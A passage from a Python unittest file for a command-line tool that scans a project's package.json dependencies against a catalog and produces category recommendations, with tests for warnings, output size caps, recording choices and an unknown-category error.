        code, out = self.run_main("--catalog", self.signal_catalog(), "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertFalse(result["existing"])
        self.assertEqual((result["categories"], result["matches"], result["match_count"]), ([], [], 0))

    def test_recommend_shows_matched_and_does_not_repeat_scan_warnings(self):
        folder = self.signal_catalog()
        self.put("package.json", json.dumps({"dependencies": {"@sentry/nextjs": "1"}}))
        self.put("broken/package.json", "{")
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(len(json.loads(out)["warnings"]), 1)
        code, out = self.run_catalog(folder, "--categories", "")
        self.assertEqual(code, 0, out)
        result = json.loads(out)
        self.assertEqual(result["warnings"], [])
        self.assertTrue(result["text"].startswith("### 이 프로젝트가 쓰는 것"))
        self.assertEqual(result["numbers"][0], "sentry")

    def test_recommend_output_fits_at_full_caps_with_all_matched(self):
        names = ["a" * 45, "b" * 45]
        folder = full_catalog(self.project / "catalog", rest="try", signals=[f"package:{n}" for n in names])
        self.put("package.json", json.dumps({"dependencies": {n: "1" for n in names}}))
        every = ",".join(c["id"] for c in CATEGORIES if c["group"] == "project")
        code, out = self.run_catalog(folder, "--categories", every)
        self.assertEqual(code, 0, out)
        self.assertLess(len(out), 30000)
        result = json.loads(out)
        self.assertEqual(len(result["numbers"]), 12 * len(CATEGORIES))
        self.assertEqual(result["text"].count(" · " + "가" * 60 + " — "), 3 * len(CATEGORIES))
        code, out = self.run_main("--catalog", folder, "scan", "--project", self.project)
        self.assertEqual(code, 0, out)
        self.assertLess(len(out), 30000)
        self.assertEqual(json.loads(out)["match_count"], 12 * len(CATEGORIES))

    def test_record_cli_accepts_empty_lists(self):
        code, out = self.run_main(
            "record", "--project", self.project, "--categories", "", "--accepted", "", "--declined", ""
        )
        self.assertEqual(code, 0)
        written = Path(json.loads(out)["written"])
        self.assertTrue(written.is_file())

    def test_unknown_category_cli_returns_1(self):
        code, out = self.run_main("recommend", "--project", self.project, "--categories", "frontend")
        self.assertEqual(code, 1)
        self.assertIn("web", out)


if __name__ == "__main__":
    unittest.main()
